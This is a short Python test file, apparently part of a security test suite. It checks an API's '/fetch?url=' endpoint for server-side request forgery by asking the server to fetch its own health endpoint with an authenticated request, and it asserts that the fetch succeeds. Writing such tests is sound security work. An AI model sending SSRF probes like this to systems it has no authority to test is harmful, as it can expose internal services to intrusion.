"""
Exploit: Server-Side Request Forgery
Endpoint: GET /fetch?url=
OWASP: API7:2023 SSRF
"""
import requests


def test_ssrf_hits_internal_health(api, alice_token):
    target = f"{api}/health"
    r = requests.get(
        f"{api}/fetch",
        params={"url": target},
        headers={"Authorization": f"Bearer {alice_token}"},
        timeout=5,
    )
    assert r.status_code == 200, r.text
    body = r.json()
    assert "status" in body.get("body", ""), body
    print("\n[!] SSRF confirmed - server fetched its own internal endpoint")
